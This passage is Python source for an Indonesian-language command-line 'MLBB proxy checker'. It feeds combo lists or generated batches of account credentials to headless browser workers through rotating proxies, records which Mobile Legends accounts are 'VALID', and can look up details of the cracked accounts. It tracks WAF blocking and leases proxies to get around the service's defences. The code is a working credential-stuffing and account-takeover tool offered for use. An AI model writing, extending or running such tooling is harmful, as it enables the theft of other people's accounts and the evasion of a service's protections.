    obv._PROXY_WAF_STREAK.clear()
    obv._LEASED_PROXIES_MEM.clear()
    obv._METER_PROXY = None
    obv._PROXY_BRIDGE = None
    obv._ACTIVE_MAIN_TASK = None
    obv._ACTIVE_MAIN_LOOP = None
    if hasattr(obv, "_VPNPOOL_CFG") and isinstance(obv._VPNPOOL_CFG, dict):
        obv._VPNPOOL_CFG["api_lease_id"] = ""
        obv._VPNPOOL_CFG["started"] = False


def _prompt_proxies(saved_file: Path) -> tuple[list[str], str, str]:
    c_cyan, c_gold, c_red, c_gray, w = obv.c(obv.CYAN), obv.c(obv.GOLD), obv.c(obv.RED), obv.c(obv.GRAY), obv.W
    default_proto = "auto"
    _step_header("1/3", "Sumber Proxy (Proxy-Only)")
    if saved_file.is_file():
        raw_saved = [ln.strip() for ln in saved_file.read_text(encoding="utf-8", errors="ignore").splitlines() if ln.strip()]
        parsed_saved = list(dict.fromkeys(u for u in (parse_proxy_line(x) for x in raw_saved) if u))
        if parsed_saved:
            print(f"  {c_gray}Tersimpan di {saved_file.name} ({len(parsed_saved)} proxy):{w}")
            for i, px in enumerate(parsed_saved[:3], 1):
                print(f"    {c_cyan}{i}.{w} {_mask_proxy_display(px)}")
            if len(parsed_saved) > 3:
                print(f"    {c_gray}... (+{len(parsed_saved) - 3} lainnya){w}")
            if obv.ask_yn(f"Pakai proxy tersimpan ({len(parsed_saved)} proxy)?", default="y"):
                proto = obv.ask("Protocol fallback untuk baris tanpa scheme (auto/http/https/socks5)", default_proto).strip().lower()
                proto = proto if proto in _VALID_PROTOCOLS else "auto"
                reg = obv.ask("Region auto-tag TrueProxies/ProxyRack (all/sea)", "all").strip().lower()
                reg = "sea" if reg == "sea" else "all"
                def_s = proto if proto in ("http", "https", "socks5") else "http"
                parsed = list(dict.fromkeys(u for u in (parse_proxy_line(x, def_s) for x in raw_saved) if u))
                if parsed:
                    return parsed, proto, reg
                obv.p_out(f"  {c_red}[!] Proxy tersimpan tidak valid, silakan input ulang.{w}")

    while True:
        print(f"  {c_gray}[1] Paste langsung (multi-baris)   [2] Load dari file .txt{w}")
        mode = obv.ask("Pilih sumber proxy (1/2)", "1").strip()
        raw_lines: list[str] = []
        if mode == "2":
            p_str = obv.ask("Path file proxy (.txt)", str(BASE_DIR / "proxies.txt")).strip()
            p_obj = Path(p_str)
            if not p_obj.is_absolute():
                for cand in (BASE_DIR / p_str, Path.cwd() / p_str):
                    if cand.is_file():
                        p_obj = cand
                        break
            if not p_obj.is_file():
                obv.p_out(f"  {c_red}[!] File tidak ditemukan: {p_obj}{w}")
                continue
            raw_lines = p_obj.read_text(encoding="utf-8", errors="ignore").splitlines()
        else:
            print(f"  {c_cyan}Paste proxy 1/baris (url, host:port:u:p, u:p@host:port, {{rand}}). Kosong+Enter selesai · Ctrl+C batal:{w}")
            eof_hit = False
            while True:
                obv._IN_SYNC_PROMPT = True
                try:
                    ln = input(f"    {c_cyan}[{len(raw_lines) + 1}]{w} proxy> ").strip()
                except EOFError:
                    eof_hit = True
                    break
                finally:
                    obv._IN_SYNC_PROMPT = False
                if not ln:
                    if raw_lines:
                        break
                    obv.p_out(f"  {c_gold}[!] Minimal 1 proxy wajib diisi.{w}")
                    continue
                raw_lines.append(ln)
            if eof_hit and not raw_lines:
                raise EOFError("stdin EOF")

        proto = obv.ask("Protocol fallback untuk baris tanpa scheme (auto/http/https/socks5)", default_proto).strip().lower()
        proto = proto if proto in _VALID_PROTOCOLS else "auto"
        reg = obv.ask("Region auto-tag TrueProxies/ProxyRack (all/sea)", "all").strip().lower()
        reg = "sea" if reg == "sea" else "all"
        def_s = proto if proto in ("http", "https", "socks5") else "http"
        parsed = list(dict.fromkeys(u for u in (parse_proxy_line(x, def_s) for x in raw_lines) if u))
        if not parsed:
            obv.p_out(f"  {c_red}[!] Tidak ada baris proxy yang valid. Coba lagi.{w}")
            continue
        saved_file.write_text("\n".join(raw_lines) + "\n", encoding="utf-8")
        return parsed, proto, reg


def _prompt_config() -> dict:
    while True:
        if obv._IS_TTY:
            os.system("cls" if os.name == "nt" else "clear")
        obv._print_box(
            "",
            [
                f"  {obv.c(obv.WHITE)}{obv.BD}* MLBB CLI PROXY CHECKER + AUTO-LOOP *{obv.W}",
                f"  {obv.c(obv.GRAY)}Platform: {obv._PLAT['tag']} ({obv._PLAT['arch']}) · Proxy-Only · Safe Ctrl+C · No Web{obv.W}",
            ],
            bc=obv.CYAN,
        )

        proxies, proto, region = _prompt_proxies(BASE_DIR / ".cli_proxies.txt")

        _step_header("2/3", "Sumber Combo & Output")
        print(f"  {obv.c(obv.GRAY)}[1] Auto-Loop Generator   [2] File Combo (.txt)   [3] File Combo -> lanjut Auto-Loop{obv.W}")
        c_mode = obv.ask("Pilih mode combo (1-3)", "1").strip()
        if c_mode not in ("1", "2", "3"):
            c_mode = "1"

        combo_file = ""
        if c_mode in ("2", "3"):
            in_dir = BASE_DIR / "input"
            cands: list[Path] = []
            if in_dir.is_dir():
                cands = sorted(
                    [f for f in in_dir.iterdir() if f.is_file() and "prox" not in f.name.lower() and not f.name.startswith(".")],
                    key=lambda x: x.stat().st_mtime,
                    reverse=True,
                )[:5]
                if cands:
                    print(f"  {obv.c(obv.GRAY)}File tersedia di input/ (ketik nomor atau path):{obv.W}")
                    for i, cf in enumerate(cands, 1):
                        print(f"    {obv.c(obv.CYAN)}{i}.{obv.W} {cf.name} {obv.c(obv.GRAY)}({_fmt_size(cf.stat().st_size)}){obv.W}")
            def_c = str(cands[0]) if cands else str(BASE_DIR / "combo.txt")
            while True:
                raw_c = obv.ask("Pilih nomor/path file combo (.txt)", "1" if cands else def_c).strip().strip('"').strip("'")
                if raw_c.isdigit() and cands and 1 <= int(raw_c) <= len(cands):
                    combo_file = str(cands[int(raw_c) - 1])
                else:
                    combo_file = raw_c
                if combo_file and not os.path.isabs(combo_file):
                    for cand in (Path.cwd() / combo_file, in_dir / combo_file, BASE_DIR / combo_file):
                        if cand.is_file():
                            combo_file = str(cand)
                            break
                if combo_file and os.path.isfile(combo_file):
                    break
                print(f"  {obv.c(obv.RED)}[!] File tidak ditemukan: {combo_file or '(kosong)'}{obv.W}")

        batch_size = 10000
        countries: list[str] = []
        gender = "all"
        gen_source = "local"
        induk_gen_url = ""
        induk_gen_token = ""
        induk_allow_http = False
        if c_mode in ("1", "3"):
            saved_gen = _load_saved_gen_cfg(BASE_DIR / _GEN_CFG_FILE)
            print(f"  {obv.c(obv.GRAY)}Database Gen: [1] Induk DB (global anti-duplikat)   [2] Lokal (.cli_seen.db){obv.W}")
            g_choice = obv.ask("Pilih sumber database gen (1/2)", "1" if saved_gen else "2").strip()
            if g_choice == "1":
                gen_source = "induk"
                while True:
                    if saved_gen:
                        print(
                            f"  {obv.c(obv.GRAY)}Tersimpan ({'ENV' if saved_gen.get('from_env') else _GEN_CFG_FILE}): "
                            f"{saved_gen['url']} · token={_mask_token_display(saved_gen['token'])}{obv.W}"
                        )
                        if obv.ask_yn("Pakai kredensial Induk Gen ini?", default="y"):
                            cand_url = saved_gen["url"]
                            cand_tok = saved_gen["token"]
                            cand_http = bool(saved_gen.get("allow_insecure_remote", False))
                        else:
                            saved_gen = None
                            continue
                    else:
                        cand_url = obv.ask("URL Induk (mis. https://panel.domain.com)", "").strip()
                        cand_http = False
                        try:
                            cand_url = normalize_induk_url(cand_url, allow_insecure_remote=False)
                        except ValueError as ve:
                            if "https://" in str(ve) and cand_url.lower().startswith("http://"):
                                obv.p_out(f"  {obv.c(obv.GOLD)}[!] {ve}{obv.W}")
                                if obv.ask_yn("Yakin lanjutkan via HTTP tanpa TLS? (token bisa disadap)", default="n"):
                                    try:
                                        cand_url = normalize_induk_url(cand_url, allow_insecure_remote=True)
                                        cand_http = True
                                    except ValueError as ve2:
                                        obv.p_out(f"  {obv.c(obv.RED)}[!] {ve2}{obv.W}")
                                        continue
                                else:
                                    continue
                            else:
                                obv.p_out(f"  {obv.c(obv.RED)}[!] {ve}{obv.W}")
                                continue
                        obv._IN_SYNC_PROMPT = True
                        try:
                            if obv._IS_TTY:
                                cand_tok = getpass.getpass("  Token Induk Gen (gcli_..., tersembunyi): ").strip()
                            else:
                                cand_tok = obv.ask("Token Induk Gen (gcli_...)", "").strip()
                        finally:
                            obv._IN_SYNC_PROMPT = False
                    try:
                        st_info = fetch_induk_gen_status(cand_url, cand_tok, allow_insecure_remote=cand_http)
                        seen_tot = int(st_info.get("seen_total") or 0)
                        max_c = int(st_info.get("max_count") or _INDUK_PULL_CHUNK_MAX)
                        obv.p_out(
                            f"  {obv.c(obv.GREEN)}[✓] Terhubung ke Induk Gen DB ({st_info.get('label', 'cli')}): "
                            f"seen_total={seen_tot:,} · max_pull={max_c:,}{obv.W}"
                        )
                        if not (saved_gen and not obv.ask_yn("Simpan/perbarui config Induk Gen di file lokal?", default="y")):
                            if not (saved_gen and saved_gen.get("from_env")):
                                _save_gen_cfg(BASE_DIR / _GEN_CFG_FILE, cand_url, cand_tok, cand_http)
                        induk_gen_url = cand_url
                        induk_gen_token = cand_tok
                        induk_allow_http = cand_http
                        break
                    except Exception as exc:
                        obv.p_out(f"  {obv.c(obv.RED)}[!] Gagal verifikasi Induk Gen DB: {_scrub_secret_text(str(exc), cand_tok)}{obv.W}")
                        saved_gen = None
                        if not obv.ask_yn("Coba masukkan ulang URL/token Induk Gen? (n = fallback Lokal)", default="y"):
                            gen_source = "local"
                            break

            bs_raw = obv.ask("Jumlah akun per batch Auto-Loop", "10000").strip()
            if bs_raw.isdigit():
                batch_size = max(100, min(200000, int(bs_raw)))
            cc_raw = obv.ask("Filter negara nama (all atau ID,MY,PH,TH,VN,SG)", "all").strip()
            if cc_raw.lower() not in ("", "all"):
                countries = [x.strip().upper() for x in cc_raw.split(",") if x.strip()]
            g_raw = obv.ask("Gender nama (all/male/female)", "all").strip().lower()
            gender = g_raw if g_raw in ("all", "male", "female") else "all"

        def_out = str(BASE_DIR / "output" / "auto_loop") if c_mode == "1" else ""
        out_dir = obv.ask("Output folder (kosong = otomatis)", def_out).strip()

        _step_header("3/3", "Performa & Konfirmasi")
        workers = obv.ask("Workers (1-30 / auto)", "auto").strip().lower() or "auto"
        tabs = obv.ask("Tabs per context (1-6 / auto)", "auto").strip().lower() or "auto"
        browsers = obv.ask("Browser processes (1-8 / auto)", "auto").strip().lower() or "auto"
        headless = obv.ask_yn("Headless mode? (sembunyikan browser)", default="y")

        pool_probe = LocalProxyPool(proxies, proto, region)
        lookup = False
        if pool_probe.lookup_capable_proxies() and obv.INFO_OK:
            lookup = obv.ask_yn("Lookup detail akun VALID lewat proxy?", default="y")
        elif not pool_probe.lookup_capable_proxies():
            obv.p_out(f"  {obv.c(obv.GOLD)}[*] Info lookup dilewati otomatis (hanya DataImpulse di pool).{obv.W}")

        p0 = urlparse(proxies[0])
        p0_tag = _mask_proxy_display(proxies[0]).split(" · ", 1)[0]
        p0_host = f"{p0.hostname}:{p0.port}" if p0.hostname and p0.port else _mask_proxy_display(proxies[0])
        combo_desc = Path(combo_file).name if combo_file else f"Auto-Loop {batch_size:,}/batch"
        if c_mode == "3":
            combo_desc = f"{Path(combo_file).name} -> Auto-Loop ({batch_size:,})"
        if c_mode in ("1", "3"):
            gen_lbl = f"Induk DB ({urlparse(induk_gen_url).netloc}, {_mask_token_display(induk_gen_token)})" if gen_source == "induk" else "Lokal (.cli_seen.db)"
            combo_desc = f"{combo_desc} [{gen_lbl}]"
        raw_out = out_dir or ("output/" + Path(combo_file).stem if combo_file else "output/auto_loop")
        try:
            out_desc = str(Path(raw_out).relative_to(BASE_DIR))
        except ValueError:
            out_desc = raw_out[-48:] if len(raw_out) > 48 else raw_out
        obv._print_box(
            "",
            [
                f"  {obv.c(obv.GREEN)}{obv.BD}RINGKASAN KONFIGURASI{obv.W}",
                f"  Proxy   : {len(proxies)}x {p0_tag} ({p0_host}) [{proto}/{region}]",
                f"  Combo   : {combo_desc}"[:62],
                f"  Output  : {out_desc}"[:62],
                f"  Engine  : w={workers} · t={tabs} · b={browsers} · {'hl' if headless else 'vis'} · lk={'on' if lookup else 'off'}",
            ],
            bc=obv.GREEN,
        )
        obv._IN_SYNC_PROMPT = True
        try:
            ans = input(f"  {obv.c(obv.CYAN)}{obv.S_YN}{obv.W} Mulai jalankan checker sekarang? {obv.c(obv.GRAY)}(y/n · Enter=y · n=ulang){obv.W}  {obv.c(obv.PURPLE)}{obv.S_YN}{obv.W} ").strip().lower()
        finally:
            obv._IN_SYNC_PROMPT = False
        if ans in ("n", "no"):
            continue

        return {
            "proxies": proxies,
            "protocol": proto,
            "region_mode": region,
            "combo_mode": c_mode,
            "combo_file": combo_file,
            "gen_source": gen_source,
            "induk_gen_url": induk_gen_url,
            "induk_gen_token": induk_gen_token,
            "induk_allow_http": induk_allow_http,
            "batch_size": batch_size,
            "countries": countries,
            "gender": gender,
            "out_dir": out_dir,
            "workers": workers,
            "tabs": tabs,
            "browsers": browsers,
            "headless": headless,
            "lookup": lookup,
        }


def _install_local_hooks(pool: LocalProxyPool) -> None:
    """Route all broker/lookup calls in old_browser_vpn to in-process LocalProxyPool (no web/Induk)."""
    for env_k in ("INDUK_URL", "AGENT_TOKEN", "UFASPROXY_URL", "UFASPROXY_TOKEN"):
        os.environ.pop(env_k, None)

    obv._load_gw_env = lambda *_a, **_kw: {}
    obv._induk_lookup_cfg = (lambda: (_LOCAL_API_URL, "local")) if pool.lookup_enabled else (lambda: ("", ""))

    async def _local_gw_api_call(_base_url, _token, method, path, payload=None, timeout_s=12.0):
        return await pool.handle_call(method, path, payload)

    def _local_gw_api_call_sync(_url, _token, method, path, payload=None, timeout_s=45.0):
        # _emergency_cleanup() hits /release synchronously at exit; handle locally without DNS/HTTP.
        if path == "/release":
            return 200, {"ok": True}
        return 404, {"error": f"unsupported local path: {method} {path}"}

    obv._gw_api_call = _local_gw_api_call
    obv._gw_api_call_sync = _local_gw_api_call_sync


def _build_obv_argv(combo_path: str, cfg: dict, status_json_path: Path, out_override: str = "") -> list[str]:
    argv = [
        "cli_proxy.py",
        combo_path,
        "--no-prompt",
        "--vpn-api-url", _LOCAL_API_URL,
        "--vpn-api-token", "local",
        "--workers", str(cfg["workers"]),
        "--status-json", str(status_json_path),
    ]
    t = str(cfg.get("tabs") or "").strip().lower()
    if t.isdigit() and 1 <= int(t) <= 6:
        argv.extend(["--tabs", t])
    b = str(cfg.get("browsers") or "").strip().lower()
    if b.isdigit() and 1 <= int(b) <= 8:
        argv.extend(["--browsers", b])
    argv.append("--headless" if cfg.get("headless", True) else "--no-headless")
    out_val = out_override or cfg.get("out_dir") or ""
    if out_val:
        argv.extend(["--out", out_val])
    return argv


async def run_cli_session(cfg: dict) -> None:
    pool = LocalProxyPool(
        cfg["proxies"],
        protocol=cfg["protocol"],
        region_mode=cfg["region_mode"],
        lookup_enabled=bool(cfg.get("lookup", False)),
    )
    prev_hooks = (obv._load_gw_env, obv._induk_lookup_cfg, obv._gw_api_call, obv._gw_api_call_sync)
    _install_local_hooks(pool)

    seen_db = BASE_DIR / ".cli_seen.db"
    loop_batch_file = BASE_DIR / ".cli_loop_batch.txt"
    status_file = Path(tempfile.gettempdir()) / f"cli_proxy_status_{os.getpid()}.json"
    c_mode = cfg["combo_mode"]

    loop = asyncio.get_running_loop()
    session_task = asyncio.current_task()

    async def _run_batch(c_path: str, out_ovr: str = "", refill_cb=None) -> str:
        _reset_obv_state_for_loop()
        obv._BATCH_REFILL_CB = refill_cb
        sys.argv = _build_obv_argv(c_path, cfg, status_file, out_override=out_ovr)
        try:
            await obv.async_main()
            return str(obv.stats.get("status") or "")
        finally:
            obv._BATCH_REFILL_CB = None

    with _SafeSigintGuard(loop, session_task) as sig_guard:
        try:
            c_path_cfg = Path(cfg["combo_file"]) if cfg.get("combo_file") else None
            def_out_dir = (BASE_DIR / "output" / c_path_cfg.stem) if (c_mode in ("2", "3") and c_path_cfg) else (BASE_DIR / "output" / "auto_loop")
            out_loop_dir = Path(cfg["out_dir"] or str(def_out_dir))
            loop_next_file = BASE_DIR / ".cli_loop_batch_next.txt"
            loop_idx = 0
            loop_prefetched: tuple[int, int] | None = None
            loop_prefetch_task: asyncio.Task | None = None
            loop_exhausted = False
            refill_lock = asyncio.Lock()

            def _generate_loop_batch_sync(target_file: Path) -> tuple[int, int]:
                if cfg.get("gen_source") == "induk":
                    return generate_batch_file_induk(
                        target_file,
                        int(cfg["batch_size"]),
                        induk_url=str(cfg.get("induk_gen_url") or ""),
                        token=str(cfg.get("induk_gen_token") or ""),
                        countries=cfg["countries"] or None,
                        gender=cfg["gender"],
                        allow_insecure_remote=bool(cfg.get("induk_allow_http", False)),
                    )
                gen_cnt = generate_batch_file(
                    target_file,
                    int(cfg["batch_size"]),
                    seen_db=seen_db,
                    countries=cfg["countries"] or None,
                    gender=cfg["gender"],
                )
                return gen_cnt, 0

            async def _drain_loop_prefetch(stop_now: bool) -> None:
                nonlocal loop_prefetched, loop_prefetch_task
                if loop_prefetch_task is None:
                    return
                t_pf = loop_prefetch_task
                loop_prefetch_task = None
                if stop_now:
                    if not t_pf.done():
                        t_pf.cancel()
                    with contextlib.suppress(asyncio.CancelledError, Exception):
                        await t_pf
                    with contextlib.suppress(OSError):
                        loop_next_file.unlink()
                    return
                try:
                    loop_prefetched = await t_pf
                except Exception:
                    loop_prefetched = None
                    with contextlib.suppress(OSError):
                        loop_next_file.unlink()

            async def _next_loop_batch_items() -> list[tuple[str, str]] | None:
                nonlocal loop_idx, loop_prefetched, loop_prefetch_task, loop_exhausted
                while not sig_guard.stop_requested and not loop_exhausted:
                    if loop_prefetched is not None and loop_next_file.is_file():
                        gen_n, seen_tot = loop_prefetched
                        loop_prefetched = None
                    elif loop_prefetch_task is not None:
                        t_pf = loop_prefetch_task
                        loop_prefetch_task = None
                        try:
                            gen_n, seen_tot = await t_pf
                        except Exception as exc:
                            obv.p_out(f"{obv.c(obv.RED)}[!] Gagal tarik batch dari Induk Gen DB: {_scrub_secret_text(str(exc), str(cfg.get('induk_gen_token') or ''))}{obv.W}")
                            return None
                    else:
                        try:
                            gen_n, seen_tot = await asyncio.to_thread(_generate_loop_batch_sync, loop_next_file)
                        except Exception as exc:
                            obv.p_out(f"{obv.c(obv.RED)}[!] Gagal tarik batch dari Induk Gen DB: {_scrub_secret_text(str(exc), str(cfg.get('induk_gen_token') or ''))}{obv.W}")
                            return None

                    if sig_guard.stop_requested:
                        with contextlib.suppress(OSError):
                            loop_next_file.unlink()
                        return None
                    if gen_n <= 0 or not loop_next_file.is_file():
                        with contextlib.suppress(OSError):
                            loop_next_file.unlink()
                        loop_exhausted = True
                        if cfg.get("gen_source") == "induk":
                            obv.p_out(f"{obv.c(obv.GOLD)}[!] Induk Gen DB kehabisan kombinasi baru (seen_total={seen_tot:,}).{obv.W}")
                        else:
                            obv.p_out(f"{obv.c(obv.GOLD)}[!] Generator kehabisan kombinasi baru di {seen_db.name}.{obv.W}")
                        return None

                    os.replace(loop_next_file, loop_batch_file)
                    loop_idx += 1
                    items = await asyncio.to_thread(_parse_unchecked_combos, loop_batch_file, out_loop_dir)
                    if not sig_guard.stop_requested:
                        loop_prefetch_task = asyncio.create_task(asyncio.to_thread(_generate_loop_batch_sync, loop_next_file))
                    if items:
                        if cfg.get("gen_source") == "induk":
                            obv.p_out(f"\n{obv.c(obv.GREEN)}[*] Auto-Loop #{loop_idx}: warm-pulled {len(items):,} akun baru dari Induk (seen_total={seen_tot:,})...{obv.W}")
                        else:
                            obv.p_out(f"\n{obv.c(obv.GREEN)}[*] Auto-Loop #{loop_idx}: warm-generated {len(items):,} akun baru...{obv.W}")
                        return items
                return None

            async def _refill_loop() -> list[tuple[str, str]] | None:
                async with refill_lock:
                    return await _next_loop_batch_items()

            if c_mode in ("2", "3"):
                c_path_obj = Path(cfg["combo_file"]) if cfg.get("combo_file") else None
                if not c_path_obj or not c_path_obj.is_file():
                    obv.p_out(f"{obv.c(obv.RED)}[!] File combo tidak ditemukan: {cfg.get('combo_file')}{obv.W}")
                    return
                if c_path_obj.stat().st_size > _CHUNK_THRESHOLD_BYTES:
                    file_out = out_loop_dir
                    chunk_file = BASE_DIR / ".cli_file_chunk.txt"
                    chunk_next_file = BASE_DIR / ".cli_file_chunk_next.txt"
                    cursor_file = chunk_file.parent / ".cli_file_cursor.json"
                    chunk_limit = min(max(int(cfg.get("batch_size") or 10000), 1000), 25000)
                    slice_idx = 0
                    st = "DONE"
                    prefetched_slice: tuple[int, int] | None = None
                    slice_prefetch_task: asyncio.Task | None = None
                    slice_eof = False
                    fp_meta = await asyncio.to_thread(_combo_file_fingerprint, c_path_obj, file_out)

                    def _prefetch_slice_sync(cur_off: int) -> tuple[int, int]:
                        next_off_box: list[int] = [cur_off]
                        n = _write_unchecked_chunk(
                            c_path_obj,
                            chunk_next_file,
                            file_out,
                            chunk_limit,
                            cursor_file=cursor_file,
                            start_offset=cur_off,
                            persist_cursor=False,
                            out_next_offset=next_off_box,
                        )
                        return n, next_off_box[0]

                    async def _refill_slice() -> list[tuple[str, str]] | None:
                        nonlocal slice_idx, prefetched_slice, slice_prefetch_task, slice_eof
                        async with refill_lock:
                            while not sig_guard.stop_requested:
                                if slice_eof:
                                    return await _next_loop_batch_items() if c_mode == "3" else None
                                if prefetched_slice is not None:
                                    n_pick, next_off = prefetched_slice
                                    prefetched_slice = None
                                elif slice_prefetch_task is not None:
                                    t_pf = slice_prefetch_task
                                    slice_prefetch_task = None
                                    try:
                                        n_pick, next_off = await t_pf
                                    except Exception:
                                        n_pick, next_off = 0, 0
                                else:
                                    c_off = await asyncio.to_thread(_read_cursor_offset, cursor_file, fp_meta)
                                    n_pick, next_off = await asyncio.to_thread(_prefetch_slice_sync, c_off)

                                if sig_guard.stop_requested:
                                    with contextlib.suppress(OSError):
                                        chunk_next_file.unlink()
                                    return None
                                if n_pick <= 0 or not chunk_next_file.is_file():
                                    slice_eof = True
                                    with contextlib.suppress(OSError):
                                        chunk_file.unlink()
                                    with contextlib.suppress(OSError):
                                        chunk_next_file.unlink()
                                    return await _next_loop_batch_items() if c_mode == "3" else None

                                slice_idx += 1
                                os.replace(chunk_next_file, chunk_file)
                                await asyncio.to_thread(_save_cursor_offset, cursor_file, fp_meta, next_off)
                                items = await asyncio.to_thread(_parse_unchecked_combos, chunk_file, file_out)
                                if not sig_guard.stop_requested:
                                    slice_prefetch_task = asyncio.create_task(asyncio.to_thread(_prefetch_slice_sync, next_off))
                                if items:
                                    obv.p_out(f"\n{obv.c(obv.GREEN)}[*] File Slice #{slice_idx}: warm-load {len(items):,} akun dari {c_path_obj.name}...{obv.W}")
                                    return items
                            return None

                    while not sig_guard.stop_requested and not slice_eof:
                        slice_idx += 1
                        if prefetched_slice is not None:
                            n_pick, next_off = prefetched_slice
                            prefetched_slice = None
                            if n_pick <= 0 or not chunk_next_file.is_file():
                                slice_eof = True
                                with contextlib.suppress(OSError):
                                    chunk_file.unlink()
                                with contextlib.suppress(OSError):
                                    chunk_next_file.unlink()
                                break
                            os.replace(chunk_next_file, chunk_file)
                            await asyncio.to_thread(_save_cursor_offset, cursor_file, fp_meta, next_off)
                            obv.p_out(f"\n{obv.c(obv.GREEN)}[*] File Slice #{slice_idx}: memuat {n_pick:,} akun belum dicek dari {c_path_obj.name}...{obv.W}")
                        else:
                            rem_chunk = await asyncio.to_thread(_unchecked_count, chunk_file, file_out)
                            if sig_guard.stop_requested:
                                break
                            if rem_chunk > 0:
                                obv.p_out(f"\n{obv.c(obv.CYAN)}[*] File Slice #{slice_idx}: melanjutkan {rem_chunk:,} akun tersisa dari {c_path_obj.name}...{obv.W}")
                            else:
                                n_pick = await asyncio.to_thread(
                                    _write_unchecked_chunk, c_path_obj, chunk_file, file_out, chunk_limit, cursor_file=cursor_file
                                )
                                if sig_guard.stop_requested:
                                    break
                                if n_pick <= 0:
                                    slice_eof = True
                                    with contextlib.suppress(OSError):
                                        chunk_file.unlink()
                                    break
                                obv.p_out(f"\n{obv.c(obv.GREEN)}[*] File Slice #{slice_idx}: memuat {n_pick:,} akun belum dicek dari {c_path_obj.name}...{obv.W}")

                        cur_off = await asyncio.to_thread(_read_cursor_offset, cursor_file, fp_meta)
                        slice_prefetch_task = asyncio.create_task(asyncio.to_thread(_prefetch_slice_sync, cur_off))
                        try:
                            st = await _run_batch(str(chunk_file), out_ovr=str(file_out), refill_cb=_refill_slice)
                        finally:
                            stop_now = sig_guard.stop_requested or st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED")
                            if slice_prefetch_task is not None:
                                t_sf = slice_prefetch_task
                                slice_prefetch_task = None
                                if stop_now:
                                    if not t_sf.done():
                                        t_sf.cancel()
                                    with contextlib.suppress(asyncio.CancelledError, Exception):
                                        await t_sf
                                    with contextlib.suppress(OSError):
                                        chunk_next_file.unlink()
                                else:
                                    with contextlib.suppress(asyncio.CancelledError, Exception):
                                        prefetched_slice = await t_sf
                            await _drain_loop_prefetch(stop_now)
                        if sig_guard.stop_requested or st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED") or slice_eof:
                            break
                        await asyncio.sleep(1.0)
                else:
                    if c_mode == "3":
                        loop_prefetch_task = asyncio.create_task(asyncio.to_thread(_generate_loop_batch_sync, loop_next_file))
                        try:
                            st = await _run_batch(str(c_path_obj), out_ovr=str(out_loop_dir), refill_cb=_refill_loop)
                        finally:
                            stop_now = sig_guard.stop_requested or st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED")
                            await _drain_loop_prefetch(stop_now)
                    else:
                        st = await _run_batch(str(c_path_obj), out_ovr=str(out_loop_dir), refill_cb=None)
                if sig_guard.stop_requested or c_mode == "2" or st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED") or loop_exhausted:
                    return

            while not sig_guard.stop_requested and not loop_exhausted:
                loop_idx += 1
                rem = await asyncio.to_thread(_unchecked_count, loop_batch_file, out_loop_dir)
                if sig_guard.stop_requested:
                    break
                if rem > 0:
                    obv.p_out(f"\n{obv.c(obv.CYAN)}[*] Auto-Loop #{loop_idx}: melanjutkan {rem:,} akun tersisa di {loop_batch_file.name}...{obv.W}")
                else:
                    if loop_prefetched is not None and loop_next_file.is_file():
                        gen_n, seen_tot = loop_prefetched
                        loop_prefetched = None
                        if gen_n > 0:
                            os.replace(loop_next_file, loop_batch_file)
                        else:
                            with contextlib.suppress(OSError):
                                loop_next_file.unlink()
                    else:
                        loop_prefetched = None
                        try:
                            gen_n, seen_tot = await asyncio.to_thread(_generate_loop_batch_sync, loop_batch_file)
                        except Exception as exc:
                            obv.p_out(f"{obv.c(obv.RED)}[!] Gagal tarik batch dari Induk Gen DB: {_scrub_secret_text(str(exc), str(cfg.get('induk_gen_token') or ''))}{obv.W}")
                            break
                    if sig_guard.stop_requested:
                        break
                    if cfg.get("gen_source") == "induk":
                        if gen_n <= 0:
                            obv.p_out(f"{obv.c(obv.GOLD)}[!] Induk Gen DB kehabisan kombinasi baru (seen_total={seen_tot:,}).{obv.W}")
                            break
                        obv.p_out(f"\n{obv.c(obv.GREEN)}[*] Auto-Loop #{loop_idx}: pulled {gen_n:,} akun baru dari Induk (seen_total={seen_tot:,}) -> mulai cek...{obv.W}")
                    else:
                        if gen_n <= 0:
                            obv.p_out(f"{obv.c(obv.GOLD)}[!] Generator kehabisan kombinasi baru di {seen_db.name}.{obv.W}")
                            break
                        obv.p_out(f"\n{obv.c(obv.GREEN)}[*] Auto-Loop #{loop_idx}: generated {gen_n:,} akun baru -> mulai cek...{obv.W}")

                if loop_prefetched is None and loop_prefetch_task is None:
                    loop_prefetch_task = asyncio.create_task(asyncio.to_thread(_generate_loop_batch_sync, loop_next_file))
                st = ""
                try:
                    st = await _run_batch(str(loop_batch_file), out_ovr=str(out_loop_dir), refill_cb=_refill_loop)
                finally:
                    stop_now = sig_guard.stop_requested or st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED")
                    await _drain_loop_prefetch(stop_now)
                if sig_guard.stop_requested or st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED") or loop_exhausted:
                    if st in ("ABORTED", "VPN_LEASE_LOST", "QUOTA_EXCEEDED", "STOPPED"):
                        obv.p_out(f"{obv.c(obv.GOLD)}[!] Auto-Loop berhenti karena status={st}.{obv.W}")
                    break
                await asyncio.sleep(2.0)
        except (KeyboardInterrupt, asyncio.CancelledError):
            obv.p_out(f"\n{obv.c(obv.GOLD)}[!] Berhenti aman — progres tersimpan.{obv.W}")
        finally:
            obv._BATCH_REFILL_CB = None
            prev_clean_sig = signal.getsignal(signal.SIGINT)
            with contextlib.suppress(Exception):
                signal.signal(signal.SIGINT, signal.SIG_IGN)
            try:
                with contextlib.suppress(OSError):
                    status_file.unlink()
                obv._emergency_cleanup()
                obv._load_gw_env, obv._induk_lookup_cfg, obv._gw_api_call, obv._gw_api_call_sync = prev_hooks
            finally:
                with contextlib.suppress(Exception):
                    signal.signal(signal.SIGINT, prev_clean_sig)


def _run_selftest() -> None:
    assert parse_proxy_line("userA:passA@gate.example.com:7000 # note") == "http://userA:passA@gate.example.com:7000"
    assert parse_proxy_line("1.2.3.4:1080:u1:p1", default_scheme="socks5") == "socks5://u1:p1@1.2.3.4:1080"
    assert parse_proxy_line("u2:p2:5.6.7.8:8080") == "http://u2:p2@5.6.7.8:8080"
    assert parse_proxy_line("10.0.0.5:3128") == "http://10.0.0.5:3128"

    pool = LocalProxyPool([
        "http://u-session-{rand}:p@gw.example.com:8080",
        "socks5://1.1.1.1:1080",
    ])
    m1 = pool.mint()
    assert m1.startswith("http://u-session-") and "{rand}" not in m1
